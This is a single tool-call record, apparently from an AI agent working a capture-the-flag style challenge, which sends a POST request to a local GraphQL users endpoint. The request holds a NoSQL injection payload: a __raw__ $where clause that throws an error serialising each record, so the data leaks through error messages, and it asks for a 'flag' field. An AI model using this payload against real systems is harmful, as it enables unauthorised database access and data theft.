# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 good 域 email 正则配合 __raw__ $where 抛错，观察错误前缀中的数据库名是否随域变化","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"email\\\\\\\": {\\\\\\\"$regex\\\\\\\": \\\\\\\"@goodyoutriedsomethingelse.com\\\\\\\"}, \\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw new Error(JSON.stringify(this))\\\\\\\"}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"identifier":"db_switch_probe_good_domain"}
```

